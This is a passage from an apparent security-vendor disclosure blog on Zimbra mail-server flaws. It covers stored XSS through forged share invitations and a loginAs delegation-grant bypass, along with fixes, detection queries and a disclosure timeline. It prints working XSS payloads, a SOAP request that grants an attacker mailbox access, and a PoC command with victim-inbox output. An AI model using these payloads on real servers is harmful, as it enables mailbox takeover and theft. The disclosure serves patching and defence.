  <grantor id="9f1c2ec3-891a-47fb-b7ec-66ab388c6487" email="&lt;img src=x onerror=alert(document.domain)&gt;@attacker.example" name=""/>
  <link id="1" name="Shared Documents" view="message" perm="r"/>
</share>
```

The identifiers need not refer to real accounts or an existing share.

The MIME part is Base64-encoded inside an ordinary multipart email. In an affected client with sharing enabled, the recipient selects the stored message and clicks **Accept Share**. The browser executes the script when the acceptance dialog opens. The final confirmation and a valid backend share are unnecessary.

*Figure 10: Classic's Accept Share dialog.*

![part-2-figure-10-classic-share-xss.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/0f9c9257b3a1c7c9.png)

For Modern, grantor.email is an ordinary address and the grantor element instead uses this name:

```html
&lt;/b&gt;&lt;iframe srcdoc=&quot;&lt;script&gt;top.alert(top.document.domain)&lt;/script&gt;&quot;&gt;&lt;/iframe&gt;&lt;b&gt;
```

*Figure 11: Modern's Accept Share dialog.*

![part-2-figure-11-modern-share-xss.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/4eb41bc6addbe1ea.png)

### Impact

Both findings begin with unauthenticated email and end with JavaScript in the authenticated Zimbra origin. The Modern payload runs in an unsandboxed same-origin iframe with access to its parent, while the Classic payload runs in the top-level page; that distinction does not meaningfully restrict mailbox access in either client.

### Fix

The [Classic patch](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93641.md#patch-diffing) and [Modern patch](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93642.md#patch-diffing) in ZCS 10.1.21 encode Classic's grantor-email fallback and Modern's sharedOwnerName before their respective HTML parsers. The server still accepts forged share notifications, but those fields no longer execute as HTML in the clients.

## Browser entry points compared

The four browser entry points have different feature and interaction requirements:

| **CVE** | **Client and feature** | **Recipient action** | **Pre-existing event/share required** |
| --- | --- | --- | --- |
| CVE-2026-93647 | Classic Calendar | Select the COUNTER message | No  |
| CVE-2026-93648 | Classic Group Calendar | Open the invitation and select **Propose New Time** | No  |
| CVE-2026-93641 | Classic Sharing | Select the message and click **Accept Share** | No  |
| CVE-2026-93642 | Modern Sharing | Select the message and click **Accept Share** | No  |

## XSS capabilities

Zimbra marks its authentication cookie, ZM_AUTH_TOKEN, as HttpOnly, but the browser attaches it to requests made by JavaScript running on the Zimbra origin. By reading the web client's CSRF token and including it in SOAP requests, the payload can perform the same mailbox operations as the signed-in recipient and read the returned data:

| **Capability** | **Relevant interface** | **Effect** |
| --- | --- | --- |
| Read and exfiltrate mail | SearchRequest, GetMsgRequest | Search across folders and retrieve messages, including attachments, from Inbox, Sent and Drafts. |
| Read other mailbox data | GetContactsRequest and mailbox REST endpoints | Retrieve contacts, calendar entries and Briefcase files available to the user. |
| Send as the victim | SendMsgRequest | Send internal or external mail through the victim's actual account. |
| Delete or modify mail | MsgActionRequest | Delete or move messages and change their read state, including to conceal malicious correspondence. |
| Forward future mail | ModifyFilterRulesRequest | Install a server-side filter that continues copying incoming mail after the payload stops running or the victim changes their password. |
| Grant folder access | FolderActionRequest | Share selected folders with an attacker-controlled account for access outside the victim's browser session. |

Ordinary forwarding filters remain subject to the administrator's forwarding policy. On releases affected by CVE-2026-50055, the [Sieve notify flaw covered in Part 1](https://www.rapid7.com/blog/post/ve-breaking-zimbra-identity-boundaries-part-1/#sieve-notify-forwarding-restriction-bypass-cve-2026-50055) provides a separate bypass of that restriction.

Mail access exposes existing conversations, password-reset links and email-delivered one-time codes for other services. The attacker can continue those conversations from the victim's account, change payment instructions or send further malicious invitations to colleagues. The ability to send the payload onward could also support an XSS worm, compromising additional mailboxes as recipients trigger it.

## Persistent mailbox access through delegation (CVE-2026-50054 and CVE-2026-137843)

Zimbra's loginAs right lets one account access another user's mailbox while authenticating with its own credentials. The delegate can read, send or delete mail without knowing the mailbox owner's password. [CVE-2026-50054](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-50054.md) lets an XSS payload grant this right to an attacker-controlled account, preserving mailbox access after the victim's session ends.

The grant request must run with authority over the victim's account, and the attacker needs an existing local account to receive it. The XSS findings provide the victim's authenticated session without revealing their credentials.

### Technical analysis

#### The original handler accepted any registered right

The web client's delegation controls offer only sendAs and sendOnBehalfOf for sending mail. They provide no option to grant mailbox access through loginAs. The original GrantRightsRequest handler checks that the request runs as the account owner, then calls handleACE() to parse each requested access-control entry (ACE):

```java
// GrantRights.handleACE(), before ZCS 10.1.20
// ... method declaration omitted ...
UserRight right = RightManager.getInstance()
    .getUserRight(eACE.getAttribute("right")); // [0] caller-selected right
GranteeType gtype = GranteeType.fromCode(eACE.getAttribute("gt"));
// ... grantee resolution and deny modifier omitted ...
return new ZimbraACE(zid, gtype, right, rightModifier, secret); // [1] ACE constructed
```

At \[0\], getUserRight() resolves any registered user right, including loginAs. The ACE returned at \[1\] goes back to GrantRights.handle(), which passes it to ACLUtil.grantRight() for storage in LDAP. There is no restriction on the requested right between that lookup and the write.

#### The fix protects only GrantRightsRequest

ZCS 10.1.20 added the following rejection after GrantRightsRequest resolves the canonical right:

```java
// GrantRights.handleACE(), ZCS 10.1.20
// ... method declaration omitted ...
UserRight right = RightManager.getInstance()
    .getUserRight(eACE.getAttribute("right"));
GrantRights.checkIfRightIsLoginAsRight(right.getName()); // [2] loginAs rejected
// ... remaining ACE construction omitted ...
```

The helper at \[2\] throws service.PERM_DENIED for loginAs. However, the older GrantPermissionRequest is still available through a separate mail-service handler. This independently implemented bypass is tracked as [CVE-2026-137843](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-137843.md). Its own parser performs the same unrestricted lookup and never calls the new helper:

```java
// GrantPermission.handleACE(), ZCS 10.1.20
// ... method declaration omitted ...
UserRight right = RightManager.getInstance()
    .getUserRight(eACE.getAttribute("right")); // [3] no loginAs check
GranteeType gtype = GranteeType.fromCode(eACE.getAttribute("gt"));
// ... grantee resolution and deny modifier omitted ...
return new ZimbraACE(zid, gtype, right, rightModifier, secret); // [4] ACE constructed
```

Changing the request from GrantRightsRequest to GrantPermissionRequest therefore reaches \[3\], returns an ACE at \[4\] and writes it through the same ACL function.

Zimbra's [SOAP reference](https://files.zimbra.com/docs/soap_api/10.1.0/api-reference/zimbraMail/GrantPermission.html) documents only viewFreeBusy and invite for this request's right field. Accepting loginAs is not required by that interface.

### Exploitation

*Figure 12: XSS creates the grant; later mailbox access uses the attacker's own credentials.*

![part-2-figure-12-mailbox-delegation.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/6813314136b97dcf.png)

JavaScript running in the victim's Zimbra origin reads the CSRF token held by the client and sends an authenticated POST to /service/soap/GrantPermissionRequest containing:

```xml
<GrantPermissionRequest xmlns="urn:zimbraMail">
  <ace right="loginAs" gt="usr" d="attacker@lab.local"/>
</GrantPermissionRequest>
```

The browser supplies the victim session cookie automatically, while the script adds the CSRF header. On ZCS 10.1.20, GrantPermissionRequest returned HTTP 200 with GrantPermissionResponse and stored the ACE, whereas an equivalent GrantRightsRequest returned service.PERM_DENIED.

The [COUNTER-to-delegation PoC](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/pocs/CVE-2026-93647/classic_counter_xss_loginas.py) performs the grant from one message selection in Classic's right-side reading-pane layout. The attacker then authenticates normally with their own credentials and selects the victim in the SOAP context:

```xml
<context xmlns="urn:zimbra">
  <authToken>ATTACKER_OWN_TOKEN</authToken>
  <account by="name">victim@lab.local</account>
</context>
```

With that context, a SearchRequest for in:inbox returns the victim's messages rather than the attacker's. The standalone [Python PoC](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/pocs/CVE-2026-137843/grantrights_loginas_delegation.py) signs in using only the attacker's credentials and lists the victim's Inbox:

```bash
python3 pocs/CVE-2026-137843/grantrights_loginas_delegation.py \
  --target https://mail.lab.local --mode exploit \
  --owner victim@lab.local \
  --grantee attacker@lab.local --grantee-pass '<attacker-password>' \
  --insecure --action inbox

[1] Authenticating as grantee (attacker@lab.local) ...
    [+] Authenticated
[+] 10 messages in victim@lab.local's Inbox
[... two delivery-failure subjects omitted ...]
Revised supplier payment deadline
Final supplier payment schedule
Quarterly payment authorization
Confidential acquisition terms
[... remaining subjects omitted ...]
```

Classic's **Preferences > Accounts > Delegates** view reported no results while the grant was active. Owner or administrator rights queries could see and revoke it, but the normal client interface did not expose it to the victim.

*Figure 13: Classic's Delegates list while the grant is active.*

![part-2-figure-13-loginas-hidden-from-delegates.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/91536d0ee8f508b6.png)

### Impact

The attacker can access the mailbox from fresh sessions authenticated with their own credentials, without triggering the XSS again. Changing the victim's password or revoking their sessions does not remove the LDAP entry, so fresh attacker sessions retain access until the grant is revoked.

### Fix

The [patch](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-50054.md#patch-diffing) in ZCS 10.1.20 blocks the original GrantRightsRequest path. The separate [GrantPermissionRequest bypass](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-137843.md) has no confirmed fixed release.

## Combining the findings

The attacks above can arrive from an external sender, but an attacker who controls a Zimbra account in the target's domain can also make the messages look like mail from a trusted colleague. Zimbra's authenticated SMTP service accepts a forged From address in that same domain; the message then comes from the organization's SPF-authorized server and receives its configured aligned DKIM signature, so DMARC can pass.

Part 1's [email impersonation flaw (CVE-2026-73571)](https://www.rapid7.com/blog/post/ve-breaking-zimbra-identity-boundaries-part-1/#email-impersonation-via-savedraftrequest-cve-2026-73571) provides another delivery route through Zimbra's application API. With one ordinary account, an attacker can impersonate an HR, IT or CEO account on the same mailbox server and distribute XSS-bearing share invitations to employees across the organization. Zimbra also places a copy in the selected sender's Sent folder.

Naming the same person as the share's grantor makes the invitation look like a genuine request from that colleague, even though no share exists. Clicking **Accept Share** runs the payload before the server processes the final acceptance, allowing the script to grant persistent access to the attacker's account.

These are four of the 17 XSS vulnerabilities Rapid7 found during this assessment. Part 3 will follow these browser payloads into Zimbra's document services, where separate server-side vulnerabilities allow code execution as the zimbra operating-system user. Part 4 will cover four local privilege-escalation flaws and demonstrate one combination that takes an attacker from a malicious email to root access.

## Remediation

Upgrade ZCS to the latest supported release. ZCS 10.1.21 fixes CVE-2026-93641, CVE-2026-93642 and CVE-2026-93647. [ZCS 10.1.22](https://wiki.zimbra.com/wiki/Zimbra_Releases/10.1.22), released on December 2, updates NGINX but leaves the remaining calendar, Scheduler and legacy delegation flaws unchanged. Consult the tracker and [Zimbra advisory](https://wiki.zimbra.com/wiki/Zimbra_Security_Advisories) for subsequent fixes.

Upgrading does not remove objects created before the update. Administrators should review account ACLs for loginAs grants, remove any entry that was not deliberately assigned, and monitor these grants outside the Delegates interface. Password changes and session revocation alone do not end that access.

The remaining findings require further vendor fixes. The tracker will be updated as corrected releases become available.

## Detection and incident response

Preserve the delivered message and its structured MIME parts. For suspicious Calendar changes, compare the RFC From, METHOD, UID, SEQUENCE, ORGANIZER and ATTENDEE and, where SMTP AUTH was used, the submitting account. The RFC sender alone is not reliable attribution when a compromised account submitted the message through Zimbra.

Decode stored xml/x-zimbra-share parts and compare the supplied grantor, grantee and link IDs with authoritative share grants. HTML metacharacters in grantor fields are suspicious regardless of whether the asserted object exists. A markup-bearing quoted From on METHOD:COUNTER is a direct indicator for CVE-2026-93647; the same pattern in a METHOD:REQUEST organizer is a direct indicator for CVE-2026-93648.

Stored loginAs grants can be found directly in LDAP, regardless of how the attacker encoded the SOAP request. Run this as the Unix zimbra account:

```bash
/opt/zimbra/bin/zmprov -l sa '(zimbraACE=*loginAs)'
```

For each result, inspect zmprov -l ga account@example.com zimbraACE, resolve the grantee UUID and compare the grant with approved delegation records. The tracker includes the [full query, example output and log search](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/detections/CVE-2026-50054.md). A stored grant is stronger evidence than a literal loginAs match in an HTTP body, which can be evaded with XML character references or JSON Unicode escapes.

For suspected browser compromise, do not stop after expiring sessions or resetting a password. Inventory effective loginAs ACEs and Sieve rules, compare them with expected delegation and forwarding policy, and revoke malicious state. The client may not expose either form of persistence in the interface the user normally checks.

## Credit

The assessment was conducted by Jonah Burgess ([CryptoCat](https://linkedin.com/in/cryptocat)), Senior Security Researcher at Rapid7, in accordance with Rapid7's [vulnerability disclosure policy](https://www.rapid7.com/security/disclosure/).

## Disclosure timeline

-   **April 17, 2026:** Rapid7 submitted its first report of 23 vulnerabilities to Zimbra, including the three iCalendar findings and the original loginAs delegation flaw.
    
-   **July 20, 2026:** [ZCS 10.1.20](https://wiki.zimbra.com/wiki/Zimbra_Releases/10.1.20) blocked the original CVE-2026-50054 request path.
    
-   **August 19, 2026:** Rapid7 submitted a second report of 32 new findings, including the four XSS vulnerabilities covered here and the bypass of the CVE-2026-50054 fix.
    
-   **August 31, 2026:** Rapid7 and Zimbra conferred via video call to prioritize remediation and discuss patch verification.
    
-   **September 8, 2026:** Rapid7 submitted a third report containing 25 lower-priority findings.
    
-   **September 17–18, 2026:** Zimbra requested 90 days from receipt of the August report before publication of full technical details. Rapid7 agreed to hold those details until November 23, 2026.
    
-   **September 24, 2026:** [ZCS 10.1.21](https://wiki.zimbra.com/wiki/Zimbra_Releases/10.1.21) fixed CVE-2026-93641, CVE-2026-93642 and CVE-2026-93647. Rapid7 presented selected findings and attack chains at BruCON in [Signed, Sealed, Compromised: Weaponizing Enterprise Mail Infrastructure](https://youtu.be/NkM4UT2z0wc).
    
-   **September 29, 2026:** Rapid7 notified Zimbra that four CVE records had been published for findings listed as patched in its advisories.
    
-   **October 23, 2026:** Rapid7 shared the published CVE records, revised scores and record scopes, and requested clarification of the previously reported data-source SSRF duplicate.
    
-   **October 30, 2026:** Zimbra requested clarification of several revised CVSS scores and the remaining disclosure schedule.
    
-   **November 4, 2026:** Rapid7 supplied the scoring rationale, PoCs and additional test results, confirmed that technical publication would begin after the agreed November 23 hold, and committed to advance notice of specific publication dates.
    
-   **November 27, 2026:** Rapid7 shared updated CVE details for the previously reported findings, followed up on outstanding duplicate and patch-status questions, and confirmed the December 2, 9 and 16 publication schedule.
    
-   **December 2, 2026:** Zimbra released [ZCS 10.1.22](https://wiki.zimbra.com/wiki/Zimbra_Releases/10.1.22), which addresses NGINX vulnerabilities but adds no fixes for the outstanding findings reported by Rapid7.
    
-   **December 2, 2026:** This disclosure blog. Rapid7 published the [full technical details and PoCs](https://github.com/jburgess-r7/zimbra-vulnerability-tracker) for the vulnerabilities reported on April 17th and August 19th.
